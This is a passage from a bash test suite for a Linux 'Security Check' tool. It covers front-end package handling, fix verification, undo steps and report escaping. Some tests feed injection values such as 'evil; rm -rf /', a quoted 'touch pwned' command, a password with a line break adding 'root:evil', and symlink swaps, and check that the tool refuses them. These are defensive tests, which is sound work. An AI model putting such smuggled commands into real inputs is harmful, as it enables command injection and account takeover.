        [[ "$_FRONT_RESULT" == added && "$(cat "$W/fe-pkg")" == "dnf install -y -- python3-pyside6" ]] && echo "front-end-dnf"
        IS_OSTREE=1; HAVE="dnf"; fe_case; r1=$_FRONT_RESULT
        IS_OSTREE=0; HAVE=""; rm -f "$STATE_DIR/front-end-offered"; fe_case
        [[ "$r1" == manual && "$_FRONT_RESULT" == manual && ! -s "$W/fe-asked" && ! -s "$W/fe-pkg" && -e "$STATE_DIR/front-end-offered" ]] && echo "front-end-no-tool"
        # Installed already (dnf would say "already installed"), yet missing: broken, not "added", nothing recorded.
        IS_OSTREE=0; HAVE="dnf"; RPM_HAVE="python3-pyside6"; rm -f "$STATE_DIR/front-end-packages"; fe_case
        [[ "$_FRONT_RESULT" == broken && ! -s "$W/fe-pkg" && -z "$(_front_pkgs_recorded)" && "$(_front_result_text)" == "python3-pyside6 is installed, yet"* ]] && echo "front-end-installed-but-broken"
        # PySide6 installed yet broken, Kirigami missing: Kirigami is offered, and the closing line still names PySide6.
        IS_OSTREE=1; HAVE="rpm-ostree"; RPM_HAVE="python3-pyside6"; rm -rf "$W/fe-qml/kirigami"; fe_case
        [[ "$_FRONT_RESULT" == restart && "$(cat "$W/fe-pkg")" == "rpm-ostree install --idempotent kf6-kirigami" \
           && "$(_front_result_text)" == "kf6-kirigami is added to the system image (used after the next restart). The window still needs more: python3-pyside6 is installed, yet"* ]] && echo "front-end-mixed-names-broken"
        # PySide6 waiting for the restart, Kirigami installed yet missing: the restart line names PySide6 only, and Kirigami as broken.
        RPMOSTREE_JSON='{"deployments":[{"staged":true,"requested-packages":["python3-pyside6"]},{"booted":true,"requested-packages":[]}]}'
        RPM_HAVE="kf6-kirigami"; rm -f "$STATE_DIR/front-end-offered"; fe_case
        [[ "$_FRONT_RESULT" == restart && "$_FRONT_MISSING" == python3-pyside6 && ! -s "$W/fe-pkg" && ! -s "$W/fe-asked" \
           && "$(_front_result_text)" == "python3-pyside6 is added to the system image (used after the next restart). The window still needs more: kf6-kirigami is installed, yet"* ]] && echo "front-end-waiting-and-broken"
        # Kirigami in the image and also requested in the waiting image: the restart brings it, not "broken".
        RPMOSTREE_JSON='{"deployments":[{"staged":true,"requested-packages":["kf6-kirigami"]},{"booted":true,"requested-packages":[]}]}'
        PYSIDE=yes; fe_case; PYSIDE=no
        [[ "$_FRONT_RESULT" == restart && "$_FRONT_MISSING" == kf6-kirigami && -z "$_FRONT_BROKEN" ]] && echo "front-end-waiting-beats-installed"
        RPMOSTREE_JSON='{"deployments":[{"booted":true,"requested-packages":[]}]}'
        mkdir -p "$W/fe-qml/kirigami"; RPM_HAVE=""; IS_OSTREE=0; HAVE="dnf"; rm -f "$STATE_DIR/front-end-packages" "$STATE_DIR/front-end-offered"
        RPM_HAVE=""
        # Nobody to ask, or a dialog that failed on the way: nothing added, and not remembered as answered.
        rm -f "$STATE_DIR/front-end-offered"; INTER=no; fe_case; r1=$_FRONT_RESULT
        INTER=yes; ui_yesno() { INTER=no; return 1; }; fe_case; r2=$_FRONT_RESULT
        ui_yesno() { printf '%s|%s|%s|%s\n' "$2" "$3" "$4" "$5" >> "$W/fe-asked"; printf '%s\n' "$1" > "$W/fe-text"
                     [[ "$2" == "Remove anyway" ]] && return "$ANSWER_ANYWAY"; return "$ANSWER"; }; INTER=yes
        INTER=no; IS_OSTREE=0; HAVE=""; fe_case; INTER=yes; IS_OSTREE=0; HAVE="dnf"
        [[ "$r1 $r2" == "declined declined" && ! -s "$W/fe-pkg" && ! -e "$STATE_DIR/front-end-offered" ]] && echo "front-end-nobody-asked-not-remembered"
        IS_OSTREE=1; HAVE="rpm-ostree"
        # Removing the app offers to remove what it added (default: keep); only known names are ever passed on.
        printf '%s\n' python3-pyside6 'evil; rm -rf /' '-y' > "$STATE_DIR/front-end-packages"
        RPMOSTREE_JSON='{"deployments":[{"staged":true,"requested-packages":["python3-pyside6"]},{"booted":true,"requested-packages":[]}]}'
        fe_clear; ANSWER=1; remove_front_end
        kept=$([[ ! -s "$W/fe-pkg" && -s "$STATE_DIR/front-end-packages" ]] && echo yes)
        ANSWER=0; _app_installed() { return 0; }; _timer_installed() { return 0; }; _refresh_menu() { :; }; uninstall_app
        [[ "$kept" == yes && "$(grep -v '^$' "$W/fe-pkg")" == "rpm-ostree uninstall --idempotent python3-pyside6" && ! -e "$STATE_DIR/front-end-packages" \
           && "$(grep -cFx 'Remove|Keep|n|careful' "$W/fe-asked")" -eq 2 ]] && echo "front-end-removed-with-the-app"
        RPMOSTREE_JSON='{"deployments":[{"booted":true,"requested-packages":[]}]}'
        # Removed by hand since: nothing asked, and the list goes.
        echo python3-pyside6 > "$STATE_DIR/front-end-packages"; fe_clear; remove_front_end
        [[ ! -s "$W/fe-asked" && ! -s "$W/fe-pkg" && ! -e "$STATE_DIR/front-end-packages" ]] && echo "front-end-gone-already"
        # Layered in the running image (not only a waiting one): offered.
        RPMOSTREE_JSON='{"deployments":[{"booted":true,"requested-packages":["python3-pyside6"]}]}'
        echo python3-pyside6 > "$STATE_DIR/front-end-packages"; fe_clear; ANSWER=1; remove_front_end
        grep -qFx 'Remove|Keep|n|careful' "$W/fe-asked" && echo "front-end-booted-layer-offered"
        # rpm-ostree's status unknown: the list is kept and offered whole, never dropped.
        for RPMOSTREE_JSON in '' 'garbage'; do fe_clear; remove_front_end; done
        [[ "$(grep -cFx 'Remove|Keep|n|careful' "$W/fe-asked")" -eq 1 && -s "$STATE_DIR/front-end-packages" ]] && echo "front-end-unknown-status-keeps-list"
        # rpm-ostree uninstall fails: kept, the app stays (default), status 1.
        RPMOSTREE_JSON='{"deployments":[{"booted":true,"requested-packages":["python3-pyside6"]}]}'
        ANSWER=0; PKG_RC=1; fe_clear; rc=0; remove_front_end || rc=$?; PKG_RC=0
        [[ $rc -eq 1 && -s "$STATE_DIR/front-end-packages" ]] && grep -qFx 'Remove anyway|Keep the app|n|careful' "$W/fe-asked" && echo "front-end-uninstall-failure-keeps-app"
        RPMOSTREE_JSON='{"deployments":[{"booted":true,"requested-packages":[]}]}'; rm -f "$STATE_DIR/front-end-packages"
        # A list that is a link is not read.
        echo python3-pyside6 > "$W/fe-elsewhere"; ln -sfn "$W/fe-elsewhere" "$STATE_DIR/front-end-packages"
        [[ -z "$(_front_pkgs_recorded)" ]] && echo "front-end-list-link-ignored"; rm -f "$STATE_DIR/front-end-packages"
        # dnf removes what needs a package too: with something else needing it, it stays.
        IS_OSTREE=0; HAVE="dnf"; RPM_E=1; RPM_HAVE="kf6-kirigami"; echo kf6-kirigami > "$STATE_DIR/front-end-packages"; fe_clear; remove_front_end
        [[ "$(cat "$W/fe-pkg")" == "rpm -e --test -- kf6-kirigami" && ! -e "$STATE_DIR/front-end-packages" ]] && grep -qFx 'Remove|Keep|n|careful' "$W/fe-asked" \
            && grep -q "^MSG Other installed programs need kf6-kirigami now, so it stays.*neochat" "$W/fe-msg" && echo "front-end-dnf-keeps-what-others-need"
        # A busy package database is not "others need it": the list stays, and removing the app stops so it can be run again.
        RPM_E=2; fe_clear; echo kf6-kirigami > "$STATE_DIR/front-end-packages"
        _app_installed() { return 0; }; _timer_installed() { return 0; }; _refresh_menu() { :; }; rc=0; uninstall_app || rc=$?
        [[ $rc -eq 1 && -s "$STATE_DIR/front-end-packages" ]] && grep -qFx 'Remove|Keep|n|careful' "$W/fe-asked" && grep -q "^ERR Could not check whether other programs need kf6-kirigami" "$W/fe-msg" \
            && grep -qFx 'Remove anyway|Keep the app|n|careful' "$W/fe-asked" && grep -q "If you keep the app, --uninstall can try again later." "$W/fe-text" && echo "front-end-busy-rpm-keeps-list-and-app"
        # ... or the app goes anyway when the person says so, and the list with it.
        ANSWER_ANYWAY=0; fe_clear; rc=0; uninstall_app || rc=$?; ANSWER_ANYWAY=1
        [[ $rc -eq 0 && ! -e "$STATE_DIR/front-end-packages" ]] && grep -q "kf6-kirigami could not be removed. Remove the Security Check app anyway? It stays installed; remove it later with: dnf remove kf6-kirigami" "$W/fe-text" \
            && echo "front-end-remove-app-anyway"
        # The dependency check reads rpm in English whatever the language (LC_ALL=C).
        RPM_E=1; echo kf6-kirigami > "$STATE_DIR/front-end-packages"; fe_clear; remove_front_end
        grep -q "^MSG Other installed programs need kf6-kirigami now, so it stays.*is needed by" "$W/fe-msg" && echo "front-end-rpm-read-in-english"
        # dnf and "Keep": nothing is checked or removed, the list stays.
        RPM_E=0; RPM_HAVE="kf6-kirigami"; echo kf6-kirigami > "$STATE_DIR/front-end-packages"; fe_clear; ANSWER=1; remove_front_end; ANSWER=0
        [[ ! -s "$W/fe-pkg" && -s "$STATE_DIR/front-end-packages" ]] && grep -qFx 'Remove|Keep|n|careful' "$W/fe-asked" && echo "front-end-dnf-keep-checks-nothing"
        # dnf: removed by hand since, the list goes quietly.
        RPM_E=0; RPM_HAVE=""; echo kf6-kirigami > "$STATE_DIR/front-end-packages"; fe_clear; remove_front_end
        [[ ! -s "$W/fe-asked" && ! -s "$W/fe-pkg" && ! -e "$STATE_DIR/front-end-packages" ]] && echo "front-end-dnf-gone-already"
        rm -f "$STATE_DIR/front-end-packages"
        IS_OSTREE=1; HAVE="rpm-ostree"; RPM_E=0; RPM_HAVE=""
        # A start of the installed app asks once; not without the app, nor without KDE dialogs, nor in a report-only run.
        rm -f "$STATE_DIR/front-end-offered"; fe_clear
        _app_installed() { return 1; }; UI_MODE=kde; offer_front_end_once
        _app_installed() { return 0; }; UI_MODE=none; offer_front_end_once
        UI_MODE=kde; FIX_MODE=report; offer_front_end_once; FIX_MODE=confirm
        n0=$(grep -c . "$W/fe-asked")
        offer_front_end_once; offer_front_end_once
        [[ "$n0" -eq 0 && "$(grep -c . "$W/fe-asked")" -eq 1 ]] && grep -q "^MSG Restart the PC to use Security Check's window" "$W/fe-msg" && echo "front-end-offered-once"
        # ... called once the run knows it may change things (after the wizard and the report-only decision).
        grep -qx '    offer_front_end_once' < <(sed -n '/^main() {/,/^}/p' "$TOOL" | grep -A1 -F 'ui_interactive || FIX_MODE="report"') && echo "front-end-offer-wired"
        # ... and --uninstall ends with what removing the app returned.
        grep -qE '^ +uninstall\) +uninstall_app \|\| exit 1; _action_end ;;$' < <(sed -n '/^main() {/,/^}/p' "$TOOL") && echo "front-end-uninstall-status-wired"
        # Installing the app says to restart for the window.
        rm -f "$STATE_DIR/front-end-packages"; fe_clear
        _install_app_files() { return 0; }; _timer_installed() { return 1; }; install_app
        grep -q "^MSG Security Check is installed.*Restart the PC to use Security Check's window: python3-pyside6 is added" "$W/fe-msg" && echo "front-end-install-says-restart"
        # The check-up's "remove layered packages" fix says that removing
        # them ends the window (and is high risk), on KDE only and only for
        # a layer that is active; other packages, other desktops and an
        # inactive request keep the usual text. Picking none
        # applies nothing. (The checklist stub writes the items to a file.)
        fe_layered() {
            : > "$W/fe-layered"
            (
                DESKTOP_ENV="$1"
                RPMOSTREE_JSON="{\"deployments\": [{\"booted\": true, \"requested-packages\": [\"htop\", \"kf6-kirigami\", \"python3-pyside6\"], \"packages\": [${2:-}]}]}"
                ui_checklist() { shift; while [[ $# -ge 3 ]]; do printf '%s|%s|%s\n' "$1" "$(_ui_item_part "$2" 2)" "$(_ui_item_part "$2" 3)" >> "$W/fe-layered"; shift 3; done; return 1; }
                rpm() { return 1; }
                apply_change() { echo "applied" >> "$W/fe-layered"; return 1; }
                fix_layered_remove python3-pyside6 kf6-kirigami htop || true
            )
        }
        fe_warn="Security Check's window needs it: after the reboot Security Check uses plain KDE dialogs. Installing the app again (--install) offers to add it back."
        fe_layered kde '"htop", "kf6-kirigami", "python3-pyside6"'
        if grep -qxF "python3-pyside6|high|${fe_warn}" "$W/fe-layered" \
            && grep -qxF "kf6-kirigami|high|${fe_warn}" "$W/fe-layered" \
            && grep -q "^htop|medium|Its programs are gone" "$W/fe-layered" \
            && ! grep -q "^htop|.*Security Check" "$W/fe-layered" && ! grep -q "^applied" "$W/fe-layered"; then
            fe_layered gnome '"htop", "kf6-kirigami", "python3-pyside6"'
            if grep -q "^python3-pyside6|medium|Its programs are gone" "$W/fe-layered" \
                && ! grep -q "Security Check" "$W/fe-layered" && ! grep -q "^applied" "$W/fe-layered"; then
                # Kirigami requested but already in the image (inactive): no warning for it.
                fe_layered kde '"htop", "python3-pyside6"'
                grep -qxF "python3-pyside6|high|${fe_warn}" "$W/fe-layered" \
                    && grep -q "^kf6-kirigami|medium|Its programs are gone" "$W/fe-layered" && echo "front-end-layered-fix-warns"
            fi
        fi
    )

    # A root run started through pkexec that stops with an error says why.
    (
        pkexec() { echo "The state folder /x is not a folder owned by root; refusing to use it." >&2; return 1; }
        _explain_pkexec() { :; }
        kdialog() { printf '%s\n' "$@" > "$W/pk-sorry.txt"; }
        UI_PREF=auto; WAYLAND_DISPLAY=wayland-0
        _elevate --check sudo
    ) < /dev/null > /dev/null 2>&1
    grep -qx -- '--sorry' "$W/pk-sorry.txt" \
        && grep -q 'Security Check stopped: The state folder /x is not a folder owned by root' "$W/pk-sorry.txt" \
        && echo "pkexec-error-shown"

    # Applied fixes are checked again: gone, still there, or after a reboot.
    RUN_TMP="$W/rt6"; mkdir -p "$RUN_TMP"; FINDINGS_FILE=""; QUIET=1
    F_SEV=(); F_CHECK=(); F_TITLE=(); F_DETAIL=(); F_MANUAL=(); F_FIX=(); F_STATE=()
    F_NOW=(); F_AFTER=(); F_WARN=(); F_VERIFY=(); F_RECHECK=()
    check_fake() { [[ -e "$W/fake-problem" ]] && finding medium "Fake problem 7" "d" "m"; return 0; }
    CHECK_ORDER=(check_fake); CHECK_WEIGHT["check_fake"]=10; CHECK_STATUS["check_fake"]=fail
    CURRENT_CHECK=check_fake; finding medium "Fake problem 3" "d" "m" fix_x; CURRENT_CHECK=""
    F_STATE[0]=fixed; SESSION_DONE=(0)
    touch "$W/fake-problem"; verify_fixes
    [[ "${F_VERIFY[0]}" == still && "${F_RECHECK[0]}" == "Fake problem 7" ]] && echo "verify-still"
    rm -f "$W/fake-problem"; F_VERIFY[0]=""; verify_fixes
    [[ "${F_VERIFY[0]}" == verified ]] && echo "verify-gone"
    compute_score; update_score_now
    [[ "$SCORE" -eq 50 && "$SCORE_NOW" -eq 100 ]] && echo "score-now-counts-verified"
    F_VERIFY[0]=reboot; verify_fixes
    [[ "${F_VERIFY[0]}" == reboot ]] && echo "verify-reboot-kept"
    # A fix pending a reboot is not counted as open (as on its dashboard row).
    [[ "$(_open_count medium)" -eq 0 ]] && echo "pending-fix-not-open"

    # Checks that depend on a fixed one run again too; what they no longer
    # find is gone, and comes back when the fix is undone.
    check_dep() { [[ -e "$W/dep-problem" ]] && finding low "Dep problem" "d" "m"; return 0; }
    CHECK_ORDER=(check_fake check_dep); CHECK_STATUS["check_dep"]=fail; CHECK_WEIGHT["check_dep"]=5
    _CHECK_DEPENDENTS["check_fake"]="check_dep"
    CURRENT_CHECK=check_dep; finding low "Dep problem" "d" "m"; CURRENT_CHECK=""
    F_VERIFY[0]=""; rm -f "$W/dep-problem"; verify_fixes
    [[ "${F_VERIFY[1]}" == gone && "$(_open_count low)" -eq 0 ]] && echo "dependent-recheck-gone"
    [[ "$(_finding_state_label 1)" == Gone* ]] && echo "gone-labelled"

    # A fix undone before the reboot it needed: open again, no reboot asked.
    RUN_ID="t6u"; mkdir -p "$(_undo_dir)"
    printf '#!/usr/bin/env bash\n# TITLE: x\n# Applied: now\n# FINDING: 0\nset -uo pipefail\ntrue\n' > "$(_undo_dir)/01-undo.done"
    F_STATE[0]=fixed; F_VERIFY[0]=reboot; NEEDS_REBOOT=1; REBOOT_REASONS=("rebase"); REBOOT_OF[0]="rebase"
    _sync_undone
    [[ "${F_STATE[0]}" == open && "$NEEDS_REBOOT" -eq 0 && ${#REBOOT_REASONS[@]} -eq 0 ]] && echo "undo-sync-ok"
    [[ -z "${F_VERIFY[1]}" ]] && echo "undo-brings-back-gone"
    F_STATE[0]=fixed; _sync_undone
    [[ "${F_STATE[0]}" == fixed ]] && echo "undo-sync-once"
    [[ "$(_undo_body "$(_undo_dir)/01-undo.done")" == true ]] && echo "undo-body-without-header"

    # Undo steps run as root, later: a path swapped for a symlink since the
    # fix must not hand the old mode to the file it now points to.
    UI_MODE=none
    ui_checklist() { return 0; }    # nothing Expected: every file is fixed
    apply_change() { printf '%s\n' "$2" >> "$W/undo-swap.sh"; return 1; }
    printf 'x\n' > "$W/swap-target"; chmod 600 "$W/swap-target"
    ln -sfn "$W/swap-target" "$W/swapped"
    : > "$W/undo-swap.sh"
    fix_strip_suid "4777|$W/swapped"
    fix_remove_world_write "root|666|$W/swapped" "${U}|666|$W/swapped"
    fix_home_mode "$U" "$W/swapped" 777
    bash "$W/undo-swap.sh" 2> /dev/null
    # (Root's own two are not even offered here: $W is under /tmp, which is
    # not root's alone. Below, the same swap on a path that is.)
    [[ "$(stat -c %a "$W/swap-target")" == 600 && "$(grep -c swapped "$W/undo-swap.sh")" -eq 2 ]] \
        && echo "undo-ignores-swapped-symlink"

    # The same for the folders above a file. As root, a mode is changed
    # only where root alone can change every folder on the way; a file
    # elsewhere is left to the person, and an undo recorded earlier does
    # nothing once a folder on its path has been swapped for a link.
    (
        RO=$(mktemp -d /var/lib/bda-ro.XXXXXX); chmod 755 "$RO"
        mkdir -p "$RO/keep" "$RO/later"; install -d -o "$U" "$RO/theirs"
        printf 'x\n' > "$RO/keep/f"; chmod 666 "$RO/keep/f"
        apply_change() { printf '%s\n' "$1" > "$W/rc-fix.sh"; printf '%s\n' "$2" > "$W/rc-undo.sh"; return 1; }
        fix_remove_world_write "root|666|$RO/keep/f"
        bash "$W/rc-fix.sh"; m1=$(stat -c %a "$RO/keep/f")
        bash "$W/rc-undo.sh"; m2=$(stat -c %a "$RO/keep/f")
        [[ "$m1" == 664 && "$m2" == 666 ]] && echo "root-chmod-on-root-path"

        printf 'x\n' > "$RO/theirs/f"; chmod 666 "$RO/theirs/f"
        : > "$W/rc-fix.sh"
        ui_msg() { printf '%s\n' "$1" > "$W/rc-msg.txt"; }
        fix_remove_world_write "root|666|$RO/theirs/f"
        [[ ! -s "$W/rc-fix.sh" && "$(stat -c %a "$RO/theirs/f")" == 666 ]] \
            && grep -qF "$RO/theirs/f" "$W/rc-msg.txt" && grep -q "by hand" "$W/rc-msg.txt" && echo "chmod-by-hand-left-out"

        printf 'x\n' > "$RO/later/f"; chmod 4755 "$RO/later/f"; chmod 600 "$RO/keep/f"
        fix_strip_suid "4755|$RO/later/f"
        mv "$RO/later" "$RO/later2"; ln -s "$RO/keep" "$RO/later"
        bash "$W/rc-undo.sh" 2> "$W/rc-undo.err"
        [[ "$(stat -c %a "$RO/keep/f")" == 600 ]] && grep -q "not changed" "$W/rc-undo.err" && echo "undo-ignores-swapped-folder"

        printf 'x\n' > "$RO/keep/g"; chmod 4755 "$RO/keep/g"
        fix_strip_suid "4755|$RO/keep/g"
        rm -f "$RO/keep/g"; ln -s "$RO/keep/f" "$RO/keep/g"
        bash "$W/rc-undo.sh" 2> "$W/rc-undo.err"
        [[ "$(stat -c %a "$RO/keep/f")" == 600 ]] && grep -q "is a link now" "$W/rc-undo.err" && echo "undo-ignores-swapped-file"
        rm -rf "$RO"
    )
    unset -f apply_change

    # A fix runs in its own session and is not stopped by a signal to the
    # tool: the tool waits for it and writes its undo step before it stops.
    RUN_TMP=$(mktemp -d "$W/runtmp.XXXXXX")
    (
        RUN_ID="t6int"
        trap _on_signal INT TERM HUP
        echo "$BASHPID" > "$W/int.pid"
        _run_change "t6 slow" "sleep 2; touch $W/int-done" "rm -f $W/int-done" > /dev/null 2>&1
        : > "$W/int-reached"
    ) &
    sleep 0.7; kill -TERM "$(cat "$W/int.pid")"; wait $! 2> /dev/null
    [[ -e "$W/int-done" && ! -e "$W/int-reached" && -f "$STATE_DIR/undo/t6int/01-undo.sh" ]] && echo "interrupt-keeps-undo"
    RUN_TMP=""

    # A new password is one line: a line break in the dialog's answer would
    # hand chpasswd a second account.
    (
        ui_yesno() { return 0; }
        ui_error() { printf '%s\n' "$1" > "$W/pw-err.txt"; }
        chpasswd() { cat > "$W/pw-called"; }
        ui_newpassword() { printf 'x\nroot:evil'; }
        rc=0; fix_set_password "$U" > /dev/null || rc=$?
        [[ $rc -eq 1 && ! -e "$W/pw-called" ]] && grep -q "line break" "$W/pw-err.txt" || exit 0
        ui_newpassword() { printf 'a good one'; }
        fix_set_password "$U" > /dev/null
        [[ "$(cat "$W/pw-called")" == "${U}:a good one" ]] && echo "password-line-break-refused"
    )

    # Text quoted in the Markdown report stays text in a viewer that
    # renders it: no HTML, link, image or code span - and a plain [name] is
    # left alone.
    [[ "$(_md '<img src=x> `a` ![i](u) [l](u) [copr:x] [r]: u \<')" == '\<img src=x> \`a\` !\[i]\(u) [l]\(u) [copr:x] [r]\: u \\\<' \
       && "$(_md_fence 'a ``` b')" == '````' && "$(_md_fence 'plain')" == '```' ]] && echo "md-text-not-markup"

    # Run from a folder that an account other than root owns, the tool says
    # so when it asks for administrator rights (not when installing).
    (
        ACTION=audit; SCRIPT_DIR="$UH"; SCRIPT_PATH="$UH/.config"
        _copy_changeable || exit 0
        SCRIPT_DIR=/usr/bin; SCRIPT_PATH=/usr/bin/env
        _copy_changeable && exit 0
        SCRIPT_DIR="$UH"; ACTION=install
        _copy_changeable || echo "copy-changeable-noted"
    )

    # A fix gets its arguments exactly as the check gave them, spaces,
    # bars and line breaks included.
    _t_fix() { [[ $# -eq 3 && "$1" == "%wheel ALL=(ALL) NOPASSWD: ALL" && "$2" == "a|b" && "$3" == $'l1\nl2' ]] && echo "fix-args-kept"; return 1; }
    finding medium "t6 args" "d" "m" _t_fix "%wheel ALL=(ALL) NOPASSWD: ALL" "a|b" $'l1\nl2'
    review_fixes $(( ${#F_SEV[@]} - 1 ))

    # Text from a repository file never runs as a command in a fix.
    apply_change() { printf '%s\n' "$1" > "$W/repo-fix.sh"; return 1; }
    fix_repo_setting "$W/none.repo" "x'; touch $W/pwned; echo '" gpgcheck 1
    bash "$W/repo-fix.sh" > /dev/null 2>&1
    [[ ! -e "$W/pwned" ]] && grep -q '^sed ' "$W/repo-fix.sh" && echo "repo-section-not-run"
    unset -f apply_change

    # Fix scripts run with a normal umask, and only from the private folder.
    UI_MODE=none
    RUN_TMP=$(mktemp -d "$W/runtmp.XXXXXX")
    _run_change "t6 umask" "touch $W/umask-probe" "" > /dev/null
    [[ "$(stat -c %a "$W/umask-probe")" == 644 ]] && echo "fix-umask-022"
    # What a fix leaves to do by hand (written to $_fix_note) is said once
    # it worked; its file does not stay.
    rc=0; o=$(QUIET=0 _run_change "t6 note" 'printf "%s\n" "Delete the old files by hand." > "$_fix_note"' "" 2>&1) || rc=$?
    o2=$(QUIET=0 _run_change "t6 quiet" "true" "" 2>&1)
    [[ $rc -eq 0 && "$o" == *"t6 note: Delete the old files by hand."* && "$o2" != *"t6 quiet:"* \
       && -z "$(find "$RUN_TMP" -name 'bazzite-note.*' -print -quit)" ]] && echo "fix-after-note-shown"
    # The note stays with its finding: the report says it where it says
    # the finding was fixed.
    (
        finding medium "t6 noted" "d" "m"; CURRENT_FINDING=$(( ${#F_SEV[@]} - 1 ))
        _run_change "t6 noted" 'printf "%s\n" "Delete the old files by hand." > "$_fix_note"' "" > /dev/null 2>&1 || exit 0
        F_STATE[CURRENT_FINDING]=fixed; F_VERIFY[CURRENT_FINDING]=verified
        [[ "$(_finding_state_label "$CURRENT_FINDING")" == "Fixed during this run - checked again: gone. Delete the old files by hand." \
           && "$(_write_markdown 2> /dev/null)" == *"gone. Delete the old files by hand."* \
           && "$(_write_html 2> /dev/null)" == *"gone. Delete the old files by hand."* ]] && echo "fix-after-note-in-report"
    )
    # A fix that failed keeps its note too, and the report says it.
    (
        ui_error() { :; }
        finding medium "t6 noted fail" "d" "m"; CURRENT_FINDING=$(( ${#F_SEV[@]} - 1 ))
        _run_change "t6 noted fail" 'printf "%s\n" "Block port 9 by hand." > "$_fix_note"; exit 1' "" > /dev/null 2>&1 && exit 0
        F_STATE[CURRENT_FINDING]=failed
        [[ "$(_finding_state_label "$CURRENT_FINDING")" == "Fix attempted, failed. Block port 9 by hand." \
           && "$(_write_markdown 2> /dev/null)" == *"failed. Block port 9 by hand."* \
           && "$(_write_html 2> /dev/null)" == *"failed. Block port 9 by hand."* ]] && echo "fix-after-note-failed-in-report"
    )
    RUN_TMP=""
    rc=0; _run_change "t6 no tmp" "touch $W/no-private-tmp" "" > /dev/null 2>&1 || rc=$?
    [[ $rc -eq 3 && ! -e "$W/no-private-tmp" ]] && echo "fix-needs-private-tmp"
    # A fix that fails while nobody can answer the rollback question is
    # not rolled back, and its undo step is kept for --undo.
    (
        UI_MODE=none; RUN_ID="t6left"; RUN_TMP=$(mktemp -d "$W/runtmp.XXXXXX"); ui_error() { :; }
        rc=0; _run_change "t6 half" "echo half > $W/t6-half; exit 1" "rm -f $W/t6-half" > /dev/null 2>&1 || rc=$?
        [[ $rc -eq 3 && -e "$W/t6-half" && -f "$STATE_DIR/undo/t6left/01-undo.sh" ]] \
            && grep -qx '# TITLE: t6 half (did not complete)' "$STATE_DIR/undo/t6left/01-undo.sh" && echo "failed-fix-left-keeps-undo"
        # ... one that is rolled back keeps no step to undo (it is marked rolled back) ...
        RUN_ID="t6back"; ui_yesno() { return 0; }
        _run_change "t6 back" "echo half > $W/t6-back; exit 1" "rm -f $W/t6-back" > /dev/null 2>&1
        [[ ! -e "$W/t6-back" && -z "$(compgen -G "$STATE_DIR/undo/t6back/*-undo.sh")" && -f "$STATE_DIR/undo/t6back/01-undo.rolledback" ]] && echo "failed-fix-rolled-back-keeps-nothing"
        # ... and a rolled-back attempt does not later mark the same fix, retried and working, as undone.
        RUN_ID="t6sync"; F_STATE[7]="open"; F_CHECK[7]="c"; F_VERIFY[7]=""; CURRENT_FINDING=7
        _run_change "s" "exit 1" "true" > /dev/null 2>&1; F_STATE[7]=failed
        rrc=0; _run_change "s" "true" "true" > /dev/null 2>&1 || rrc=$?; F_STATE[7]=fixed
        [[ $rrc -eq 0 && -f "$STATE_DIR/undo/t6sync/02-undo.sh" ]] || echo "retry did not apply: $rrc"
        _sync_undone > /dev/null 2>&1
        [[ $rrc -eq 0 && -f "$STATE_DIR/undo/t6sync/02-undo.sh" && "${F_STATE[7]}" == fixed && "${F_VERIFY[7]}" != undone ]] && echo "rolled-back-attempt-not-an-undo" || echo "sync after rollback: ${F_STATE[7]} ${F_VERIFY[7]}"
        CURRENT_FINDING=""
        # A signal while the rollback runs waits until it is marked rolled back.
        RUN_ID="t6rbsig"
        ( trap _on_signal INT TERM HUP; pid=$BASHPID
          _run_change "t6 rbsig" "exit 1" "kill -HUP $pid; sleep 1" ) > "$W/t6-rbsig.out" 2>&1; rc=$?
        # (130 is the tool's own stop; a shell killed by HUP would end with 129.)
        [[ $rc -eq 130 && -f "$STATE_DIR/undo/t6rbsig/01-undo.rolledback" ]] && echo "rollback-interrupted-is-marked" \
            || echo "rbsig rc=$rc $(ls "$STATE_DIR/undo/t6rbsig" | tr '\n' ' ')"
        # ... one whose rollback fails keeps its step, once ...
        RUN_ID="t6bad"
        _run_change "t6 bad" "echo half > $W/t6-bad; exit 1" "exit 4" > /dev/null 2>&1
        [[ -e "$W/t6-bad" && "$(compgen -G "$STATE_DIR/undo/t6bad/*-undo.sh" | wc -l)" -eq 1 ]] && echo "failed-rollback-keeps-undo-once"
        # ... one left as it is by the person says so in a window too ...
        RUN_ID="t6leave"; ui_yesno() { return 1; }; ui_interactive() { return 0; }; ui_msg() { printf '%s\n' "$1" > "$W/t6-leave-msg"; }
        UI_MODE=kde; _ui_dialog() { return 4; }; ui_busy_start() { :; }; ui_busy_stop() { :; }; ui_error() { :; }
        _run_change "t6 leave" "echo half > $W/t6-leave; exit 1" "rm -f $W/t6-leave" > /dev/null 2>&1
        UI_MODE=none
        [[ -f "$STATE_DIR/undo/t6leave/01-undo.sh" ]] && grep -q '"t6 leave" was left as it is. Its undo step was kept' "$W/t6-leave-msg" && echo "failed-fix-left-says-so"
        # ... but on the terminal only the printed line says it (no second copy in a window).
        RUN_ID="t6leavetty"; : > "$W/t6-leave-msg"; UI_MODE="tty"
        _run_change "t6 leave tty" "echo half > $W/t6-leavetty; exit 1" "rm -f $W/t6-leavetty" > /dev/null 2>&1
        UI_MODE=none
        [[ -f "$STATE_DIR/undo/t6leavetty/01-undo.sh" && ! -s "$W/t6-leave-msg" ]] && echo "failed-fix-left-not-twice-on-terminal"
        # ... and one interrupted at the rollback question keeps it too.
        RUN_ID="t6hup"; ui_yesno() { kill -HUP "$BASHPID"; sleep 1; return 1; }; : > "$W/t6-hup-msg"
        ( UI_MODE=kde; ui_msg() { echo left >> "$W/t6-hup-msg"; }; trap _on_signal INT TERM HUP
          _run_change "t6 hup" "echo half > $W/t6-hup; exit 1" "rm -f $W/t6-hup" ) > /dev/null 2>&1; rc=$?
        [[ $rc -eq 130 && -e "$W/t6-hup" && -f "$STATE_DIR/undo/t6hup/01-undo.sh" && ! -s "$W/t6-hup-msg" ]] && echo "failed-fix-interrupted-at-question-keeps-undo" \
            || echo "hup at question: rc=$rc"
    )
    # An action whose window stopped working on the way ends with status 1 and says so.
    (
        ACTION=install; UI_MODE=none; ui_interactive() { [[ "$UI_MODE" != none ]]; }
        ( _action_end ) 2> "$W/action-end.err"; r1=$?
        UI_MODE=kde; ( _action_end ) 2>/dev/null; r2=$?
        [[ "$r1 $r2" == "1 0" ]] && grep -q -- "--install: the window stopped working, so it may not have finished" "$W/action-end.err" && echo "action-end-after-lost-window"
    )
    # On the terminal, Enter is "no" for a question that changes the PC, whatever its default.
    (
        # (An earlier test removed ui_choice3 from this shell: take it again.)
